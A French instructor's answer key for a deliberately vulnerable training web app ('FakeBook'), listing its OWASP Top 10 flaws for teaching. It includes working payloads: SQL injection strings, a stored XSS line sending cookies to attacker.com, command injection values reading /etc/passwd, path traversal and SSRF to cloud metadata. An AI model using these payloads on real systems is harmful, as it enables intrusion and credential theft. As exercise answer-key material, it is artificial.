# Vulnérabilités — FakeBook (TP OWASP)

Ce document liste toutes les failles intentionnellement introduites dans l'application.
**À destination de l'enseignant uniquement.**

---

## A01 — Broken Access Control

### IDOR (Insecure Direct Object Reference)
- **Route** : `GET /profile/:id`
- **Fichier** : `src/server.js`
- **Description** : N'importe quel visiteur (non authentifié) peut accéder au profil de n'importe quel utilisateur en changeant l'`id` dans l'URL. Aucune vérification que l'utilisateur connecté correspond à l'`id` demandé.
- **Exploit** : `http://localhost:3100/profile/1`, `/profile/2`, `/profile/3`

### Bypass du panneau admin
- **Route** : `GET /admin`
- **Fichier** : `src/server.js`
- **Description** : L'accès admin est contrôlé par le paramètre GET `?role=admin` au lieu d'une vérification du rôle en session. N'importe qui peut accéder au panneau d'administration.
- **Exploit** : `http://localhost:3100/admin?role=admin`

### Path Traversal
- **Route** : `GET /tools/file?name=`
- **Fichier** : `src/server.js`
- **Description** : Le paramètre `name` est concaténé directement à `/var/www/` sans normalisation ni validation. Permet la lecture de fichiers arbitraires sur le système.
- **Exploit** : `http://localhost:3100/tools/file?name=../etc/passwd`

---

## A02 — Cryptographic Failures

### Mots de passe stockés en clair
- **Fichier** : `src/server.js` — route `POST /register`
- **Description** : Les mots de passe sont insérés en base de données sans aucun hashage (`bcrypt`, `argon2`, etc.).
- **Vérification** : Visible dans phpMyAdmin (table `users`, colonne `password`) ou via le panneau `/admin?role=admin`.

### Cookie de session accessible via JavaScript
- **Fichier** : `src/server.js`
- **Description** : L'option `httpOnly: false` sur le cookie de session permet à du JavaScript malveillant (ex : XSS) de lire la valeur du cookie via `document.cookie`.

### Secret de session faible
- **Fichier** : `src/server.js`
- **Description** : Le secret utilisé pour signer les sessions est `secret123`, trivial à deviner ou à bruteforcer.

### Credentials dans l'URL (GET)
- **Route** : `GET /` avec paramètres `?email=&password=`
- **Fichier** : `src/views/home.ejs`, `src/server.js`
- **Description** : Le formulaire de connexion rapide envoie email et mot de passe en méthode GET, exposant les credentials dans l'URL, l'historique du navigateur et les logs serveur.

---

## A03 — Injection

### SQL Injection — Connexion
- **Route** : `POST /login`
- **Fichier** : `src/server.js`
- **Description** : Les paramètres `email` et `password` sont concaténés directement dans la requête SQL.
- **Exploit** : Email = `admin@example.com' --` (mot de passe quelconque)
- **Exploit** : Email = `' OR '1'='1' --` (accès sans compte)

### SQL Injection — Recherche
- **Route** : `GET /search?q=`
- **Fichier** : `src/server.js`
- **Description** : Le paramètre `q` est injecté directement dans un `LIKE '%...%'` sans paramétrage.
- **Exploit** : `q=x' UNION SELECT 1,username,email,password,role,bio,avatar_url FROM users -- `
- **Exploit** : `q=' AND SLEEP(3) --` (blind SQLi)

### SQL Injection — Inscription
- **Route** : `POST /register`
- **Fichier** : `src/server.js`
- **Description** : Les champs `username`, `email`, `bio` sont concaténés directement dans l'INSERT.

### SQL Injection — Commentaire
- **Route** : `POST /post/:id/comment`
- **Fichier** : `src/server.js`
- **Description** : Le contenu du commentaire est injecté directement dans la requête INSERT.

### XSS Stored (Cross-Site Scripting)
- **Route** : `POST /post/:id/comment` + `GET /post/:id`
- **Fichier** : `src/server.js`, `src/views/post.ejs`
- **Description** : Le contenu des commentaires est stocké en base sans sanitisation, puis affiché avec `<%-` (non échappé) dans la vue EJS. Tout visiteur du post exécutera le script.
- **Exploit** : Poster comme commentaire : `<script>alert(document.cookie)</script>`
- **Exploit** : `<img src=x onerror="fetch('https://attacker.com/?c='+document.cookie)">`

### Command Injection
- **Route** : `GET /tools/ping?host=`
- **Fichier** : `src/server.js`
- **Description** : Le paramètre `host` est passé directement à `exec('ping -c 3 ' + host)` sans validation.
- **Exploit** : `host=8.8.8.8; whoami`
- **Exploit** : `host=8.8.8.8 && cat /etc/passwd`

---

## A04 — Insecure Design

### Pas de rate limiting
- **Fichier** : `src/server.js`
- **Description** : Aucun mécanisme ne limite le nombre de tentatives de connexion. Une attaque par force brute est possible sur `/login`.

### Validation côté client uniquement
- **Fichier** : `src/views/register.ejs`
- **Description** : La longueur minimale du mot de passe (attribut `minlength="6"`) n'est vérifiée que par le navigateur. Il suffit d'envoyer la requête POST directement (via curl ou Burp) pour contourner cette contrainte.

---

## A05 — Security Misconfiguration

### Stack traces exposées en HTTP 500
- **Fichier** : `src/server.js`
- **Description** : En cas d'erreur serveur (ex : requête SQL invalide), la stack trace Node.js complète est renvoyée dans la réponse HTTP, révélant la structure du code, les chemins de fichiers et les versions de bibliothèques.
- **Exploit** : Injecter une requête SQL invalide pour déclencher une erreur.

### Absence de headers de sécurité
- **Fichier** : `src/server.js`
- **Description** : Le middleware `helmet` n'est pas utilisé. Les headers `Content-Security-Policy`, `X-Frame-Options`, `X-Content-Type-Options`, etc. sont absents.

---

## A06 — Vulnerable and Outdated Components

### axios@0.21.1
- **Fichier** : `src/package.json`
- **CVE** : CVE-2021-3749
- **Description** : Cette version d'axios est vulnérable à un déni de service par expression régulière (ReDoS) sur des URLs malformées.

---

## A07 — Identification and Authentication Failures

### Session non détruite à la déconnexion
- **Route** : `GET /logout`
- **Fichier** : `src/server.js`
- **Description** : La déconnexion se contente de mettre `req.session.user = null` sans appeler `req.session.destroy()`. La session reste valide côté serveur ; le cookie de session peut être réutilisé.

### Pas de lockout après tentatives échouées
- **Fichier** : `src/server.js`
- **Description** : Aucune limite sur les tentatives de connexion échouées. Couplé à l'absence de captcha, cela permet le bruteforce.

---

## A09 — Security Logging and Monitoring Failures

### Mots de passe loggés en clair
- **Routes** : `POST /login`, `GET /`
- **Fichier** : `src/server.js`
- **Description** : À chaque tentative de connexion, le mot de passe en clair est écrit dans les logs via `console.log`.
- **Vérification** : `docker-compose logs -f app` pendant une connexion.

---

## A10 — Server-Side Request Forgery (SSRF)

### Fetch URL sans validation
- **Route** : `GET /tools/fetch?url=`
- **Fichier** : `src/server.js`
- **Description** : Le paramètre `url` est passé directement à `axios.get()` sans validation ni liste blanche. Permet d'atteindre des services internes non exposés publiquement.
- **Exploit** : `url=http://localhost:3000` (app elle-même)
- **Exploit** : `url=http://db:3306` (base de données interne)
- **Exploit** : `url=http://169.254.169.254/latest/meta-data/` (metadata AWS en environnement cloud)

---

## Récapitulatif

| OWASP 2021 | Faille | Route / Fichier |
|------------|--------|----------------|
| A01 | IDOR profil | `GET /profile/:id` |
| A01 | Bypass admin | `GET /admin?role=admin` |
| A01 | Path traversal | `GET /tools/file?name=` |
| A02 | Passwords en clair | `POST /register` → BDD |
| A02 | Cookie httpOnly:false | `server.js` config session |
| A02 | Secret session faible | `server.js` |
| A02 | Credentials en GET | `GET /?email=&password=` |
| A03 | SQL injection login | `POST /login` |
| A03 | SQL injection recherche | `GET /search?q=` |
| A03 | SQL injection inscription | `POST /register` |
| A03 | XSS stored | `POST /post/:id/comment` |
| A03 | Command injection | `GET /tools/ping?host=` |
| A04 | Pas de rate limiting | `server.js` |
| A04 | Validation client uniquement | `register.ejs` |
| A05 | Stack traces exposées | Tous les handlers d'erreur |
| A05 | Pas de headers sécurité | `server.js` (no helmet) |
| A06 | axios@0.21.1 (CVE-2021-3749) | `package.json` |
| A07 | Session non détruite | `GET /logout` |
| A07 | Pas de lockout bruteforce | `server.js` |
| A09 | Passwords loggés | `POST /login`, `GET /` |
| A10 | SSRF | `GET /tools/fetch?url=` |
